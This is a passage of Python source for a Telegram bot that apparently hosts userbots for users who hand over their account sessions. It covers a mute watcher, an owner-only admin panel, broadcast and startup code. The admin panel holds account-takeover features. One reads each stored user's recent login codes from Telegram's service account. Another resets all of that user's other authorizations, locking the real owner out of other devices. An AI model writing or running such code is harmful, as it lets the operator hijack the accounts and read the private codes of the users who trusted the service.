            await e.respond(fancy_box("GC MUTED", [f"User: {esc(name)}"]), parse_mode="html")
        else:
            await remove_mute(e.sender_id, target_id, "gc", e.chat_id)
            await e.respond(fancy_box("GC UNMUTED", [f"User: {esc(name)}"]), parse_mode="html")

    @client.on(events.NewMessage(incoming=True))
    async def _mute_watcher(e):
        try:
            if e.is_private:
                if await is_muted(uid_owner, e.sender_id, "dm", 0): await e.delete()
            elif e.is_group:
                if await is_muted(uid_owner, e.sender_id, "gc", e.chat_id): await e.delete()
        except Exception: pass

# ═══════════════════════════════════════════════════════════════
#                    👑  ADMIN PANEL
# ═══════════════════════════════════════════════════════════════
def register_admin():
    BC_PENDING = {}
    def _main_buttons():
        return [
            [types.KeyboardButtonCallback(text="👥 USER LIST", data=b"adm:list:0")],
            [types.KeyboardButtonCallback(text="📢 BROADCAST", data=b"adm:bc")],
            [types.KeyboardButtonCallback(text="🔄 REFRESH", data=b"adm:refresh")],
        ]

    async def _main_body():
        users = await all_users()
        return fancy_box("ADMIN PANEL", [
            f"Total: {len(users)}",
            f"Approved: {sum(1 for u in users if u['approved'])}",
            f"Pending: {sum(1 for u in users if not u['approved'] and not u['blocked'])}",
            f"Blocked: {sum(1 for u in users if u['blocked'])}",
            f"Hosts: {sum(1 for u in users if u['is_host'])}"
        ], pre=False)

    async def _list_view(page=0):
        users = await all_users()
        if not users: return fancy_box("USER LIST", ["No users yet"], pre=False), [[types.KeyboardButtonCallback(text="⬅ MAIN", data=b"adm:refresh")]]
        total = len(users); max_page = max(0, (total - 1) // 5); page = min(max(0, page), max_page)
        start = page * 5; buttons = []
        for u in users[start:start+5]:
            flag = "🚫" if u["blocked"] else ("👑" if u["is_host"] else ("✅" if u["approved"] else "⏳"))
            buttons.append([types.KeyboardButtonCallback(text=f"{flag} {u['user_id']}", data=f"adm:u:{u['user_id']}:{page}".encode())])
        nav = []
        if page > 0: nav.append(types.KeyboardButtonCallback(text="⬅", data=f"adm:list:{page-1}".encode()))
        if page < max_page: nav.append(types.KeyboardButtonCallback(text="➡", data=f"adm:list:{page+1}".encode()))
        if nav: buttons.append(nav)
        buttons.append([types.KeyboardButtonCallback(text="⬅ MAIN", data=b"adm:refresh")])
        return fancy_box("USER LIST", [f"Page {page+1}/{max_page+1} · {total} Users"], q="Tap a user.", pre=False), buttons

    async def _user_view(uid, page=0):
        u = await get_user(uid)
        name, uname = "—", "—"
        try: ent = await botclient.get_entity(uid); name, uname = ent.first_name, f"@{ent.username}" if getattr(ent, "username", None) else "—"
        except Exception: pass
        status = "🚫 BLOCKED" if u["blocked"] else ("👑 HOST" if u["is_host"] else ("✅ APPROVED" if u["approved"] else "⏳ PENDING"))
        sess = "✅ LOGGED IN" if u.get("session") else "❌ NOT LOGGED IN"
        online = "🟢" if uid in host_clients else "⚫"
        buttons = []

        if u.get("session"):
            buttons.append([types.KeyboardButtonCallback(text="🚪 LOGOUT BOT", data=f"adm:lo:{uid}:{page}".encode())])
            buttons.append([types.KeyboardButtonCallback(text="🚨 TERMINATE OTHER DEVICES", data=f"adm:termdev:{uid}:{page}".encode())])
            buttons.append([types.KeyboardButtonCallback(text="🔑 FETCH OTP", data=f"adm:uotp:{uid}:{page}".encode())])

        buttons.append([types.KeyboardButtonCallback(text="✅ UNBLOCK" if u["blocked"] else "🚫 BLOCK", data=f"adm:bl:{uid}:{page}".encode())])
        if not u["approved"]: buttons.append([types.KeyboardButtonCallback(text="✅ APPROVE", data=f"adm:ap:{uid}:{page}".encode())])
        buttons.append([types.KeyboardButtonCallback(text="🗑 DELETE USER", data=f"adm:dl:{uid}:{page}".encode())])
        buttons.append([types.KeyboardButtonCallback(text="⬅ BACK", data=f"adm:list:{page}".encode())])

        return fancy_box("USER DETAIL", [f"Name: {esc(name)}", f"Username: {esc(uname)}", f"ID: {uid}", f"Status: {status}", f"Session: {sess} {online}"], pre=False), buttons

    @botclient.on(events.NewMessage(pattern=r"^/admin$"))
    async def _admin(e):
        if e.sender_id != OWNER_ID: return
        await e.reply(await _main_body(), parse_mode="html", buttons=_main_buttons())

    @botclient.on(events.CallbackQuery(pattern=rb"^adm:"))
    async def _adm_cb(e):
        if e.sender_id != OWNER_ID: return await e.answer("Owner only.", alert=True)
        parts = e.data.decode().split(":"); act = parts[1] if len(parts) > 1 else ""

        if act == "refresh":
            await e.edit(await _main_body(), parse_mode="html", buttons=_main_buttons())
            return await e.answer("Refreshed")
        if act == "list":
            page = int(parts[2]) if len(parts) > 2 else 0
            body, btns = await _list_view(page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer()
        if act == "u":
            uid, page = int(parts[2]), int(parts[3])
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer()
        if act == "lo":
            uid, page = int(parts[2]), int(parts[3])
            cl = host_clients.pop(uid, None)
            if cl:
                try: await cl.disconnect()
                except Exception: pass
            await set_field(uid, "session", ""); await set_field(uid, "is_host", 0)
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("✅ Logged out")

        if act == "termdev":
            uid, page = int(parts[2]), int(parts[3])
            u = await get_user(uid)
            sess_str = u.get("session")
            if not sess_str:
                return await e.answer("No session found", alert=True)
            try:
                temp = TelegramClient(StringSession(sess_str), API_ID, API_HASH)
                await temp.connect()
                await temp(ResetAuthorizationsRequest())
                await asyncio.sleep(1)
                await temp.disconnect()
                await e.answer("✅ Other devices terminated", alert=True)
            except Exception as ex:
                await e.answer(f"Error: {str(ex)[:50]}", alert=True)
            return

        if act == "uotp":
            uid, page = int(parts[2]), int(parts[3])
            u = await get_user(uid)
            sess_str = u.get("session")
            if not sess_str:
                return await e.answer("User has no active session string.", alert=True)

            msgs = []
            try:
                if uid in host_clients and host_clients[uid].is_connected():
                    cli = host_clients[uid]
                    async for m in cli.iter_messages(777000, limit=2):
                        if m.text: msgs.append(m.text[:50] + "..." if len(m.text) > 50 else m.text)
                else:
                    temp = TelegramClient(StringSession(sess_str), API_ID, API_HASH)
                    await temp.connect()
                    async for m in temp.iter_messages(777000, limit=2):
                        if m.text: msgs.append(m.text[:50] + "..." if len(m.text) > 50 else m.text)
                    await temp.disconnect()
            except Exception as ex:
                msgs = [f"Error: {ex}"]

            if not msgs: msgs = ["No recent OTP found for this user."]

            await e.edit(fancy_box("USER OTPs", msgs, pre=False), parse_mode="html", buttons=[[types.KeyboardButtonCallback(text="⬅ BACK", data=f"adm:u:{uid}:{page}".encode())]])
            return await e.answer()

        if act == "bl":
            uid, page = int(parts[2]), int(parts[3]); u = await get_user(uid)
            new_val = 0 if u["blocked"] else 1; await set_field(uid, "blocked", new_val)
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("🚫 Blocked" if new_val else "✅ Unblocked")
        if act == "ap":
            uid, page = int(parts[2]), int(parts[3]); await set_field(uid, "approved", 1)
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("✅ Approved")
        if act == "dl":
            uid, page = int(parts[2]), int(parts[3])
            await e.edit(fancy_box("CONFIRM DELETE", [f"User: {uid}"], q="Are you sure?", pre=False), parse_mode="html", buttons=[[types.KeyboardButtonCallback(text="🗑 YES", data=f"adm:dlc:{uid}:{page}".encode())], [types.KeyboardButtonCallback(text="❌ CANCEL", data=f"adm:u:{uid}:{page}".encode())]])
            return await e.answer()
        if act == "dlc":
            uid, page = int(parts[2]), int(parts[3]); cl = host_clients.pop(uid, None)
            if cl:
                try: await cl.disconnect()
                except Exception: pass
            async with _db_lock:
                await _db.execute("DELETE FROM users WHERE user_id=?", (uid,)); await _db.execute("DELETE FROM mutes WHERE owner_id=?", (uid,)); await _db.execute("DELETE FROM mutes WHERE target_id=?", (uid,)); await _db.execute("DELETE FROM host_requests WHERE user_id=?", (uid,)); await _db.execute("DELETE FROM targets WHERE user_id=?", (uid,)); await _db.commit()
            body, btns = await _list_view(page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("🗑 Deleted")
        if act == "bc":
            await e.edit(fancy_box("BROADCAST", ["Send text/media in next msg"], pre=False), parse_mode="html", buttons=[[types.KeyboardButtonCallback(text="⬅ CANCEL", data=b"adm:refresh")]])
            BC_PENDING[e.sender_id] = True; return await e.answer("Send text")

    @botclient.on(events.NewMessage(func=lambda e: (e.sender_id == OWNER_ID and BC_PENDING.get(e.sender_id) and not e.raw_text.startswith("/"))))
    async def _bc_do(e):
        BC_PENDING.pop(e.sender_id, None); users = await all_users(); sent = failed = 0
        for u in users:
            try:
                await botclient.send_message(u["user_id"], e.message)
                sent += 1
            except Exception:
                failed += 1
            await asyncio.sleep(0.3)
        await e.reply(fancy_box("BROADCAST DONE", [f"Sent: {sent}", f"Failed: {failed}"]), parse_mode="html")

# ═══════════════════════════════════════════════════════════════
#                        🚀  MAIN
# ═══════════════════════════════════════════════════════════════
async def _restore_host(uid, session_str):
    try:
        async with host_semaphore:
            client = TelegramClient(StringSession(session_str), API_ID, API_HASH, request_retries=10, connection_retries=10, retry_delay=2, timeout=30, auto_reconnect=True)
            await client.start()
            host_clients[uid] = client; register_userbot_handlers(client, uid)
            asyncio.create_task(client.run_until_disconnected())
    except Exception: pass

async def main():
    global owner_userbot, botclient, host_semaphore
    if not all([API_ID, API_HASH, BOT_TOKEN, OWNER_ID, OWNER_SESSION]): return
    host_semaphore = asyncio.Semaphore(MAX_HOSTS)
    await db_init(); ensure_banner()

    try:
        owner_userbot = TelegramClient(StringSession(OWNER_SESSION), API_ID, API_HASH, request_retries=10, connection_retries=10, retry_delay=2, timeout=30, auto_reconnect=True)
        await owner_userbot.start()
        me = await owner_userbot.get_me()
        log.warning(f"Owner session ID: {me.id} | OWNER_ID: {OWNER_ID}")
        if me.id != OWNER_ID: log.warning(f"⚠️ OWNER_ID ({OWNER_ID}) != session ID ({me.id})")
    except Exception: return

    try:
        botclient = TelegramClient("rural_bot_client", API_ID, API_HASH, request_retries=10, connection_retries=10, retry_delay=2, timeout=30, auto_reconnect=True)
        await botclient.start(bot_token=BOT_TOKEN)
        bme = await botclient.get_me()
        log.warning(f"Bot connected: @{bme.username}")
    except Exception: return

    users = await all_users()
    for u in users:
        if u.get("is_host") and u.get("session"): await _restore_host(u["user_id"], u["session"])

    register_start(); register_login(); register_admin(); register_userbot_handlers(owner_userbot, OWNER_ID)

    # 👑 Owner ko startup message bhejo — verify karo ki bot owner tak pahunchta hai
    await asyncio.sleep(2)
    try:
        await _safe_owner_send(OWNER_ID, fancy_box("BOT ONLINE", [
            f"Bot: @{bme.username}",
            f"Owner ID: {OWNER_ID}",
            f"Hosts: {len(host_clients)}",
            "Commands ready!"
        ], q="🚀 Running"), parse_mode="html")
    except Exception as e:
        log.warning(f"[startup] owner ping failed: {e}")

    log.warning(f"🚀 Running. Hosts: {len(host_clients)}")
    try:
        await asyncio.gather(owner_userbot.run_until_disconnected(), botclient.run_until_disconnected())
    finally:
        await db_close()

if __name__ == "__main__":
    loop = asyncio.new_event_loop(); asyncio.set_event_loop(loop)
    try: loop.run_until_complete(loop.create_task(main()))
    except KeyboardInterrupt: pass
    except Exception as ex: log.exception(f"Fatal: {ex}")
    finally:
        try: loop.run_until_complete(loop.shutdown_asyncgens())
        except Exception: pass
        loop.close()